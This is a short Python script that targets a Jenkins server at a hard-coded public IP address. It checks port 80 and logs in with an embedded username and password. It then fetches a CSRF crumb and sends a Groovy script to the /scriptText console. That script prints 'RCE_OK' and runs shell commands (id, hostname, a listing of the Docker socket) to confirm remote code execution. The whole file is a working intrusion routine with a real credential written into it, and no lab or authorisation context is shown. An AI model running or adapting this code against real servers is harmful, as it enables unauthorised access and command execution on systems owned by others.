import json, os, socket, time
from pathlib import Path
import requests

TARGET='4.240.92.88'
OUT=Path('jtest_out'); OUT.mkdir(exist_ok=True)
R={'tcp80':{}, 'steps':{}}
try:
    s=socket.create_connection((TARGET,80),timeout=12); s.close(); R['tcp80']={'open':True}
except Exception as e:
    R['tcp80']={'open':False,'err':repr(e)}

s=requests.Session()
s.headers.update({'Host':'4.240.92.88','User-Agent':'artex-i27013-jtest'})
base='http://4.240.92.88'
try:
    r=s.get(base+'/login',timeout=30)
    R['steps']['login_get']={'status':r.status_code,'len':len(r.content),'head':r.text[:300]}
    r=s.post(base+'/j_spring_security_check',data={'j_username':'infyu','j_password':'ArtexJenkins!2026#Root','from':'/','Submit':'Sign in'},timeout=30,allow_redirects=False)
    R['steps']['login_post']={'status':r.status_code,'location':r.headers.get('location'),'len':len(r.content),'head':r.text[:200]}
    r=s.get(base+'/whoAmI',timeout=30)
    R['steps']['whoami']={'status':r.status_code,'head':r.text[:500]}
    r=s.get(base+'/crumbIssuer/api/json',timeout=30)
    R['steps']['crumb']={'status':r.status_code,'body':r.text[:500]}
    crumb=None
    try: crumb=r.json().get('crumb')
    except Exception: pass
    script='''println "RCE_OK " + new Date();
println(["bash","-c","id; hostname; ls -l /var/run/docker.sock; docker version --format '{{.Server.Version}}' 2>&1"].execute().text)'''
    r=s.post(base+'/scriptText',data={'script':script},headers={'Jenkins-Crumb':crumb or ''},timeout=90)
    R['steps']['scriptText']={'status':r.status_code,'body':r.text[:10000]}
except Exception as e:
    R['error']=repr(e)
(OUT/'jenkins_test.json').write_text(json.dumps(R,indent=1))
print(json.dumps(R,indent=1)[:15000])